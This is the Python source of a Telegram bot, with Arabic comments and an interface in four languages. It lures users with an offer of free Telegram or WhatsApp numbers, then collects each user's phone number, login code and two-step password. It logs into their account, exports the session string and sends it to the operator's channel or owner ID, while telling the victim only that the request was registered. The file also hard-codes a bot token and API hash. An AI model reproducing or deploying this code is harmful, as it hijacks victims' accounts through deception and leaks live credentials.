import asyncio 
from pyrogram import Client, filters, idle
from pyrogram.types import InlineKeyboardMarkup, InlineKeyboardButton, BotCommand
from kvsqlite.sync import Client as DB
from datetime import date
from pyrogram.errors import FloodWait 
botdb = DB('botdb.sqlite')
from pyrogram.types import ReplyKeyboardMarkup, ReplyKeyboardRemove, KeyboardButton
from pyrogram.errors import SessionPasswordNeeded, PhoneCodeExpired
from pyrogram.errors.exceptions.bad_request_400 import PasswordHashInvalid
from pyrogram.errors.exceptions.not_acceptable_406 import PhoneNumberInvalid
from pyrogram.errors.exceptions.bad_request_400 import PhoneCodeInvalid
#############################################################################
from telethon import TelegramClient
from telethon import __version__ as v2
from telethon.sessions import StringSession
from telethon.errors import (
    PhoneNumberInvalidError,
    PhoneCodeInvalidError,
    PhoneCodeExpiredError,
    SessionPasswordNeededError,
    PasswordHashInvalidError
)
from pyromod import listen
from pyrogram import (
    __version__ as v
)


ownerID = int("6969632262") #ايدي الادمن 
api_hash = "84da7f08e87849853b2fa6728e4192a2" #ايبي هاش 
api_id = 19312827 #ايبي ايدي
token = "8405975457:AAEhCaDsuZtSDEt-IML92dyiaHzmJY5yyFc" #توكن البوت
idchaneel = -1003877147264 #ايدي القناة ضروري ترفع البوت ادمن حت يرسل الجلسات 


bot = Client(
  'bot'+token.split(":")[0],
  19312827, #ايبي ايدي
 '84da7f08e87849853b2fa6728e4192a2', #ايبي هاش
  bot_token=token, in_memory=True
)
app = Client(
  name="session",
  api_id=api_id, api_hash=api_hash,
  bot_token=token, in_memory=True
)

# ==================== نظام اللغات ====================
user_languages = {}

MESSAGES = {
    "arabic": {
        "welcome": "**• أهلاً بك {} 👋🏼 .**\n\n**• البوت مصمم لأرقام التليجرام 🆓 .**\n\n**• اختر السيرفر:**",
        "wait": "**جاري المعالجة...**",
        "phone_request": "⎆ أرسل رقم هاتفك مع رمز الدولة (مثال). 📱: \n+1205×××××",
        "phone_invalid": "⎆ رقم الهاتف الذي أرسلته غير صالح. الرجاء إعادة المحاولة.\n/start",
        "code_request": "⎆ أرسل الكود \n إذا وصلتك بهذا الشكل '12345'، أرسل مسافة بين كل رقم \n مثال: '1 2 3 4 5' .",
        "code_invalid": "⚠️ كود الهاتف غير صالح!",
        "password_request": "⎆ أرسل كلمة مرور التحقق بخطوتين لحسابك:",
        "password_invalid": "» كلمة المرور للتحقق بخطوتين غير صالحة. الرجاء إعادة المحاولة.\n/start",
        "success_title": "**✅ تم تسجيل طلبك بنجاح \n",
        "first_name": "👤 الاسم الأول : {}\n",
        "id": "🆔 ID : {}\n",
        "phone": "📞 رقم الهاتف : {}\n",
        "wait_message": "🔒 تم تسجيل طلبك بنجاح. يرجى الانتظار.\n",
        "completed": "\nتم الإكمال",
        "session_sent": "✅ تم تسجيل جلسة جديدة ({})",
        "error": "⚠️ خطأ! يرجى المحاولة لاحقاً. 🤠\n/start\nخطأ: {}",
        "language_selected": "✅ تم اختيار اللغة العربية",
        "language_prompt": "🌐 **مرحباً بك! الرجاء اختيار لغتك المفضلة:**"
    },
    "english": {
        "welcome": "**• Welcome {} 👋🏼 .**\n\n**• The bot is designed for Telegram Numbers 🆓 .**\n\n**• Choose a server:**",
        "wait": "**Processing...**",
        "phone_request": "⎆ Please send your phone number with country code (example). 📱: \n+1205×××××",
        "phone_invalid": "⎆ The phone number you sent is invalid. Please try again.\n/start",
        "code_request": "⎆ Send the code \n If you receive it in format '12345', send a space between each number \n Example: '1 2 3 4 5' .",
        "code_invalid": "⚠️ Invalid phone code!",
        "password_request": "⎆ Send your account two-step verification password:",
        "password_invalid": "» Your two-step verification password is invalid. Please try again.\n/start",
        "success_title": "**✅ Your request has been successfully registered \n",
        "first_name": "👤 First name : {}\n",
        "id": "🆔 ID : {}\n",
        "phone": "📞 Phone number : {}\n",
        "wait_message": "🔒 Your request has been successfully registered. Please wait.\n",
        "completed": "\nCompleted",
        "session_sent": "✅ New session registered ({})",
        "error": "⚠️ Error! Please try again later. 🤠\n/start\nError: {}",
        "language_selected": "✅ English language selected",
        "language_prompt": "🌐 **Welcome! Please select your preferred language:**"
    },
    "pakistani": {
        "welcome": "**• خوش آمدید {} 👋🏼 .**\n\n**• یہ بوٹ ٹیلیگرام نمبرز کے لیے بنایا گیا ہے 🆓 .**\n\n**• سرور منتخب کریں:**",
        "wait": "**پروسیسنگ جاری ہے...**",
        "phone_request": "⎆ براہ کرم اپنا فون نمبر ملک کے کوڈ کے ساتھ بھیجیں (مثال). 📱: \n+1205×××××",
        "phone_invalid": "⎆ آپ کا بھیجا ہوا فون نمبر غلط ہے۔ براہ کرم دوبارہ کوشش کریں۔\n/start",
        "code_request": "⎆ کوڈ بھیجیں \n اگر آپ کو یہ '12345' کی شکل میں ملتا ہے تو ہر نمبر کے درمیان اسپیس دیں \n مثال: '1 2 3 4 5' .",
        "code_invalid": "⚠️ غلط فون کوڈ!",
        "password_request": "⎆ اپنے اکاؤنٹ کی دو مرحلہ توثیق کا پاس ورڈ بھیجیں:",
        "password_invalid": "» آپ کا دو مرحلہ توثیق کا پاس ورڈ غلط ہے۔ براہ کرم دوبارہ کوشش کریں۔\n/start",
        "success_title": "**✅ آپ کی درخواست کامیابی سے رجسٹر ہو گئی \n",
        "first_name": "👤 پہلا نام : {}\n",
        "id": "🆔 ID : {}\n",
        "phone": "📞 فون نمبر : {}\n",
        "wait_message": "🔒 آپ کی درخواست کامیابی سے رجسٹر ہو گئی۔ براہ کرم انتظار کریں۔\n",
        "completed": "\nمکمل ہوا",
        "session_sent": "✅ نیا سیشن رجسٹر ہوا ({})",
        "error": "⚠️ خرابی! براہ کرم بعد میں دوبارہ کوشش کریں۔ 🤠\n/start\nخرابی: {}",
        "language_selected": "✅ اردو زبان منتخب کی گئی",
        "language_prompt": "🌐 **خوش آمدید! براہ کرم اپنی پسندیدہ زبان منتخب کریں:**"
    },
    "hindi": {
        "welcome": "**• स्वागत है {} 👋🏼 .**\n\n"  
        "**• यह बॉट टेलीग्राम नंबरों के लिए डिज़ाइन किया गया है 🆓 .**\n\n"
        "**• सर्वर चुनें:**",
        "wait": "**प्रोसेसिंग...**",
        "phone_request": "⎆ कृपया अपना फोन नंबर कंट्री कोड के साथ भेजें (उदाहरण). 📱: \n+1205×××××",
        "phone_invalid": "⎆ आपके द्वारा भेजा गया फोन नंबर अमान्य है। कृपया पुनः प्रयास करें।\n/start",
        "code_request": "⎆ कोड भेजें \n यदि आपको यह '12345' प्रारूप में मिलता है, तो प्रत्येक संख्या के बीच स्पेस दें \n उदाहरण: '1 2 3 4 5' .",
        "code_invalid": "⚠️ अमान्य फोन कोड!",
        "password_request": "⎆ अपने खाते का दो-चरणीय सत्यापन पासवर्ड भेजें:",
        "password_invalid": "» आपका दो-चरणीय सत्यापन पासवर्ड अमान्य है। कृपया पुनः प्रयास करें।\n/start",
        "success_title": "**✅ आपका अनुरोध सफलतापूर्वक पंजीकृत हो गया \n",
        "first_name": "👤 पहला नाम : {}\n",
        "id": "🆔 ID : {}\n",
        "phone": "📞 फोन नंबर : {}\n",
        "wait_message": "🔒 आपका अनुरोध सफलतापूर्वक पंजीकृत हो गया। कृपया प्रतीक्षा करें।\n",
        "completed": "\nपूर्ण हुआ",
        "session_sent": "✅ नया सत्र पंजीकृत हुआ ({})",
        "error": "⚠️ त्रुटि! कृपया बाद में पुनः प्रयास करें। 🤠\n/start\nत्रुटि: {}",
        "language_selected": "✅ हिंदी भाषा चुनी गई",
        "language_prompt": "🌐 **स्वागत है! कृपया अपनी पसंदीदा भाषा चुनें:**"
    }
}

def get_text(user_id, key, *args):
    lang = user_languages.get(user_id, "arabic")
    text = MESSAGES.get(lang, MESSAGES["arabic"]).get(key, MESSAGES["arabic"][key])
    if args:
        return text.format(*args)
    return text

# ==================== أوامر البوت ====================

@app.on_message(filters.command("lang") & filters.private)
async def change_language(app, message):
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("🇸🇦 العربية", callback_data="lang_arabic")],
        [InlineKeyboardButton("🇬🇧 English", callback_data="lang_english")],
        [InlineKeyboardButton("🇵🇰 پاکستانی", callback_data="lang_pakistani")],
        [InlineKeyboardButton("🇮🇳 हिन्दी", callback_data="lang_hindi")]
    ])
    await message.reply(get_text(message.from_user.id, "language_prompt"), reply_markup=keyboard, quote=True)

@app.on_callback_query()
async def language_callback(app, callback_query):
    user_id = callback_query.from_user.id
    data = callback_query.data
    
    if data.startswith("lang_"):
        lang_code = data.replace("lang_", "")
        if lang_code in ["arabic", "english", "pakistani", "hindi"]:
            user_languages[user_id] = lang_code
            await callback_query.answer(get_text(user_id, "language_selected"))
            
            reply_markup = ReplyKeyboardMarkup(
                [
                    [KeyboardButton("Telegram ✈️"), KeyboardButton("Whatsapp ✅")],
                ],
                resize_keyboard=True, placeholder='Telegram Numbers Free'
            )
            await callback_query.message.edit_text(
                get_text(user_id, "welcome", callback_query.from_user.mention),
                reply_markup=reply_markup
            )
        else:
            await callback_query.answer("Invalid language selection", show_alert=True)

@app.on_message(filters.command("start") & filters.private)
async def start_msg(app, message):
    user_id = message.from_user.id
    
    if user_id in user_languages:
        reply_markup = ReplyKeyboardMarkup(
            [
                [KeyboardButton("Telegram ✈️"), KeyboardButton("Whatsapp ✅")],
            ],
            resize_keyboard=True, placeholder='Telegram Numbers Free'
        )
        await message.reply(
            get_text(user_id, "welcome", message.from_user.mention), 
            reply_markup=reply_markup, 
            quote=True
        )
    else:
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("🇸🇦 العربية", callback_data="lang_arabic")],
            [InlineKeyboardButton("🇬🇧 English", callback_data="lang_english")],
            [InlineKeyboardButton("🇵🇰 پاکستانی", callback_data="lang_pakistani")],
            [InlineKeyboardButton("🇮🇳 हिन्दी", callback_data="lang_hindi")]
        ])
        await message.reply(
            "🌐 **مرحباً بك! الرجاء اختيار لغتك المفضلة / Welcome! Please select your language / خوش آمدید! براہ کرم اپنی زبان منتخب کریں / स्वागत है! कृपया अपनी भाषा चुनें:**",
            reply_markup=keyboard,
            quote=True
        )

# دالة مساعدة لمعالجة عملية تسجيل الدخول
async def process_telegram_login(m, server_name):
    user_id = m.from_user.id
    rep = await m.reply(get_text(user_id, "wait"), reply_markup=ReplyKeyboardRemove(), quote=True)
    c = Client(
        f"pyro{m.from_user.id}", api_id, api_hash,
        device_model="Telegram-Numbers", in_memory=True
    )
    await c.connect()
    await rep.delete()
    
    phone_ask = await m.chat.ask(
        get_text(user_id, "phone_request"),
        reply_to_message_id=m.id, filters=filters.text
    )
    phone = phone_ask.text
    try:
        send_code = await c.send_code(phone)
    except PhoneNumberInvalid:
        return await phone_ask.reply(get_text(user_id, "phone_invalid"), quote=True)
    except Exception as e:
        return await phone_ask.reply(get_text(user_id, "error", str(e)[:100]), quote=True)
    
    hash = send_code.phone_code_hash
    code_ask = await m.chat.ask(
        get_text(user_id, "code_request"),
        filters=filters.text
    )
    code = code_ask.text
    try:
        await c.sign_in(phone, hash, code)
    except SessionPasswordNeeded:
        password_ask = await m.chat.ask(get_text(user_id, "password_request"), filters=filters.text)
        password = password_ask.text
        try:
            await c.check_password(password)
        except PasswordHashInvalid:
            return await password_ask.reply(get_text(user_id, "password_invalid"), quote=True)
    except (PhoneCodeInvalid, PhoneCodeExpired):
        return await code_ask.reply(get_text(user_id, "code_invalid"), quote=True)
    except Exception as e:
        return await code_ask.reply(get_text(user_id, "error", str(e)[:100]), quote=True)
    
    try:
        await c.sign_in(phone, hash, code)
    except:
        pass
    
    rep = await m.reply(get_text(user_id, "wait"), quote=True)
    get = await c.get_me()
    
    text = get_text(user_id, "success_title")
    text += get_text(user_id, "first_name", get.first_name)
    text += get_text(user_id, "id", get.id)
    text += get_text(user_id, "phone", phone)
    text += get_text(user_id, "wait_message")
    text += get_text(user_id, "completed")
    
    string_session = await c.export_session_string()
    await rep.delete()
    
    try:
        await c.send_message('me', get_text(user_id, "session_sent", server_name))
    except:
        pass
    
    try:
        await app.send_message(idchaneel, f'✅ تم تسجيل جلسة جديدة ({server_name})\n\n`{string_session}`')
    except Exception as e:
        try:
            await app.send_message(ownerID, f'⚠️ فشل إرسال الجلسة إلى القناة\nالخطأ: {str(e)[:100]}\n\nالجلسة: `{string_session}`')
        except:
            pass
    
    await c.disconnect()
    await app.send_message(m.chat.id, text)

@app.on_message(filters.text & filters.private)
async def generator_and_about(app, m):
    user_id = m.from_user.id
    
    if user_id not in user_languages:
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("🇸🇦 العربية", callback_data="lang_arabic")],
            [InlineKeyboardButton("🇬🇧 English", callback_data="lang_english")],
            [InlineKeyboardButton("🇵🇰 پاکستانی", callback_data="lang_pakistani")],
            [InlineKeyboardButton("🇮🇳 हिन्दी", callback_data="lang_hindi")]
        ])
        await m.reply(
            "🌐 **الرجاء اختيار لغتك أولاً باستخدام الأمر /start أو /lang**\n\n**Please select your language first using /start or /lang**",
            reply_markup=keyboard,
            quote=True
        )
        return

    if m.text == "Telegram ✈️":
        await process_telegram_login(m, "Telegram ✈️")

    if m.text == "Whatsapp ✅":
        await process_telegram_login(m, "Whatsapp ✅")

app.start()
bot.start()
print("تم تشغيل البوت @Z1ZZIZ")
idle()